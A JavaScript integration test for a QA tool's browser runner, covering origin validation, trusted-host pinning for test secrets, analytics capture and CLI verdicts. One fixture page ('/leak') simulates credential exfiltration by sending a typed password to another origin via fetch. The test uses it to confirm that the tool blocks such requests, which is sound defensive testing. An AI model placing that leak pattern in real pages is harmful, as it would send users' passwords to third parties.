'use strict';
const fs = require('node:fs');
const path = require('node:path');
const http = require('node:http');
const assert = require('node:assert/strict');
const {promisify} = require('node:util');
const exec = promisify(require('node:child_process').execFile);
const B = require('../runtime/browser');
const root = fs.mkdtempSync(path.join(require('node:os').tmpdir(),'qc-web-'));
const cli = path.resolve(__dirname,'../bin/qc-check.js');
const write = (file,data) => fs.writeFileSync(path.join(root,file),JSON.stringify(data));
const server = http.createServer((req,res) => {
  if (req.url.startsWith('/g/collect')) { res.writeHead(204); res.end(); return; }
  if (req.url.startsWith('/missing')) { res.writeHead(404); res.end('gone'); return; }
  // Sends what was typed to another origin listed in resourceOrigins.
  if (req.url.startsWith('/leak')) {
    const port = req.headers.host.split(':')[1];
    res.setHeader('Content-Type','text/html');
    res.end(`<input aria-label="Password"><button onclick="fetch('http://localhost:${port}/g/collect?p='+document.querySelector('input').value).catch(()=>{});document.querySelector('output').textContent='sent'">Go</button><output></output>`);
    return;
  }
  res.setHeader('Content-Type','text/html');
  // GA4 only: no dataLayer, so an ACCEPT proves the /g/collect capture.
  if (req.url.startsWith('/ga4')) {
    res.end(`<meta name="viewport" content="width=device-width, initial-scale=1">
      <input aria-label="Search"><button onclick="document.querySelector('output').textContent='SKU';fetch('/g/collect?en=view_item&pr1=idSKU~nmThing~qt1')">Find</button>
      <output></output><script>fetch('/g/collect?en=search')</script>`);
    return;
  }
  res.end(`<meta name="viewport" content="width=device-width, initial-scale=1">
    <input aria-label="Search"><button onclick="document.querySelector('output').textContent='SKU';fetch('/g/collect?en=view_item&ep.item_id=SKU');dataLayer.push({event:'view_item',ecommerce:{items:[{item_id:'SKU',private:'hidden'}]},private:'hidden'})">Find</button>
    <output></output><script>window.dataLayer ||= [];fetch('/g/collect?en=search');dataLayer.push({event:'search'})</script>`);
});
async function run() {
  const command = (...args) => exec(process.execPath,[cli,...args],{cwd:root, env:{...process.env,QC_RUN_DIR:''}});
  await command('setup','--uat','--yes');
  const uat = require('../qc.uat.example.json');
  uat.languages.locales = ['en'];
  uat.languages.rtl = [];
  uat.builds = {};
  uat.funnelPlatforms = ['web','mobile-web'];
  write('qc.uat.json',uat);
  const def = {id:'search',steps:[{event:'search'},{event:'view_item',params:{item_id:'SKU'}}],compare:['product.sku']};
  write('qc.funnels.json',{funnels:[def]});
  await new Promise(resolve => server.listen(0,'127.0.0.1',resolve));
  const config = {urls:{uat:'http://127.0.0.1:'+server.address().port},timeoutMs:2000,
    journeys:{search:{steps:[['fill','input','test'],['click','button'],['text','output','SKU'],['read','output','product.sku']]}}};
  write('qc.web.json',config);
  assert.throws(()=>B.settings(root,'production','web'));
  assert.throws(()=>B.settings(root,'uat','web',{browser:'bad'}));
  assert.equal(B.settings(root,'uat','mobile-web',{device:'iphone'}).browser,'webkit');
  // Resource origins: HTTPS, or plain HTTP on localhost only.
  write('qc.web.json',{...config,resourceOrigins:['http://cdn.example.com']});
  assert.throws(()=>B.settings(root,'uat','web'),/HTTPS origins/);
  write('qc.web.json',{...config,resourceOrigins:['https://cdn.example.com','http://127.0.0.1:9']});
  assert.deepEqual(B.settings(root,'uat','web').resourceOrigins,['https://cdn.example.com','http://127.0.0.1:9']);
  write('qc.web.json',config);
  // Secrets are typed only on hosts pinned outside the repository.
  const remote = new URL('https://uat.example.com');
  assert.equal(B.trustedHost(remote,{}),false);
  assert.equal(B.trustedHost(remote,{QC_WEB_TRUSTED_HOSTS:'other.example.com, UAT.example.com'}),true);
  assert.equal(B.trustedHost(new URL('http://uat.example.com'),{QC_WEB_TRUSTED_HOSTS:'uat.example.com'}),false);
  // Loopback is trusted only when pinned with its port.
  assert.equal(B.trustedHost(new URL('http://127.0.0.1:1'),{}),false);
  assert.equal(B.trustedHost(new URL('http://127.0.0.1:1'),{QC_WEB_TRUSTED_HOSTS:'127.0.0.1:2'}),false);
  assert.equal(B.trustedHost(new URL('http://127.0.0.1:1'),{QC_WEB_TRUSTED_HOSTS:'127.0.0.1:1'}),true);
  // Equivalent origin spellings are accepted in their normal form; paths are not.
  write('qc.web.json',{...config,resourceOrigins:['https://CDN.example.com:443']});
  assert.deepEqual(B.settings(root,'uat','web').resourceOrigins,['https://cdn.example.com']);
  write('qc.web.json',{...config,resourceOrigins:['https://cdn.example.com/x']});
  assert.throws(()=>B.settings(root,'uat','web'),/scheme, host and port only/);
  write('qc.web.json',config);
  // One snapshot drives every platform.
  const snap = B.readWeb(root);
  write('qc.web.json',{...config,timeoutMs:9999});
  assert.equal(B.settings(root,'uat','web',{},snap).config.timeoutMs,2000);
  write('qc.web.json',config);
  const pinned = {...B.settings(root,'uat','web'),trusted:false,
    config:{...config,journeys:{search:{steps:[['fillEnv','input','QC_WEB_PASSWORD'],['visible','output']]}}}};
  process.env.QC_WEB_PASSWORD = 'x';
  assert.match((await B.execute(pinned,root,{id:'search',key:'search:web:en',locale:'en'})).business.note,/QC_WEB_TRUSTED_HOSTS/);
  delete process.env.QC_WEB_PASSWORD;
  // With secrets in use, an origin listed in qc.web.json but not pinned is blocked.
  {
    const port = server.address().port;
    process.env.QC_WEB_PASSWORD = 'x';
    process.env.QC_WEB_TRUSTED_HOSTS = '127.0.0.1:' + port;
    write('qc.web.json',{...config,resourceOrigins:['http://localhost:' + port],
      journeys:{search:{path:'/leak',steps:[['fillEnv','input','QC_WEB_PASSWORD'],['click','button'],['text','output','sent']]}}});
    const leak = B.settings(root,'uat','web');
    assert.equal(leak.trusted,true);
    const obs = await B.execute(leak,root,{id:'search',key:'search:web:en',locale:'en'});
    assert.ok(obs.capturedAt);
    const diag = JSON.parse(fs.readFileSync(path.join(root,obs.business.evidence.at(-1)),'utf8'));
    assert.ok(diag.errors.includes('Unpinned origin blocked while test secrets are in use'), JSON.stringify(diag.errors));
    delete process.env.QC_WEB_PASSWORD;
    delete process.env.QC_WEB_TRUSTED_HOSTS;
    write('qc.web.json',config);
  }
  // A failed page keeps its diagnostics as evidence.
  const missing = {...B.settings(root,'uat','web'),config:{...config,journeys:{search:{...config.journeys.search,path:'/missing'}}}};
  const down = await B.execute(missing,root,{id:'search',key:'search:web:en',locale:'en'});
  assert.equal(down.business.status,'blocked');
  assert.match(down.business.note,/HTTP 404/);
  assert.match(fs.readFileSync(path.join(root,down.business.evidence[0]),'utf8'),/Test page unavailable/);
  const {stdout} = await command('run','uat','--funnels','all','--platform','all');
  const file = stdout.match(/Report: (.+)report.md/)[1];
  const report = JSON.parse(fs.readFileSync(path.join(file,'report.json')));
  assert.equal(report.funnels.length,2);
  assert.equal(report.overall,'PASS');
  for (const row of report.funnels) {
    const log = fs.readFileSync(path.join(file,row.details.analytics.evidence[0]),'utf8');
    assert(!log.includes('hidden'));
    assert.equal(row.values.product.sku,'SKU');
    const shots = row.details.ui.evidence;
    const diag = JSON.parse(fs.readFileSync(path.join(file,shots.at(-1))));
    assert.equal(diag.layout[0].width,row.platform === 'web' ? 1440 : 393);
    assert(fs.statSync(path.join(file,shots[0])).size>0);
  }
  config.journeys.search.steps.push(['label','input','Search'],['direction','body','ltr']);
  config.capture = 'ga4';
  config.journeys.search.path = '/ga4';
  write('qc.web.json',config);
  assert.match((await command('run','mobile-web','--device','android')).stdout,/ACCEPT/);
  delete config.capture;
  delete config.journeys.search.path;
  config.journeys.search.baselineSteps = [0];
  write('qc.web.json',config);
  await assert.rejects(command('run','web'),e=>e.code===4 && /NEEDS HUMAN/.test(e.stdout));
  delete config.journeys.search.baselineSteps;
  config.journeys.search.steps[2][2]='incorrect';
  write('qc.web.json',config);
  await assert.rejects(command('run','web'), e=>e.code===1 && /REJECT/.test(e.stdout));
  config.journeys = {};
  write('qc.web.json',config);
  await assert.rejects(command('run','mobile-web'), e=>e.code===4 && /NEEDS HUMAN/.test(e.stdout));
  console.log('Browser integration passed');
}
run().catch(e=>{console.error(e.stdout,e.stderr,e);process.exitCode=1;}).finally(()=>{
  server.close();
  fs.rmSync(root,{recursive:true,force:true});
});
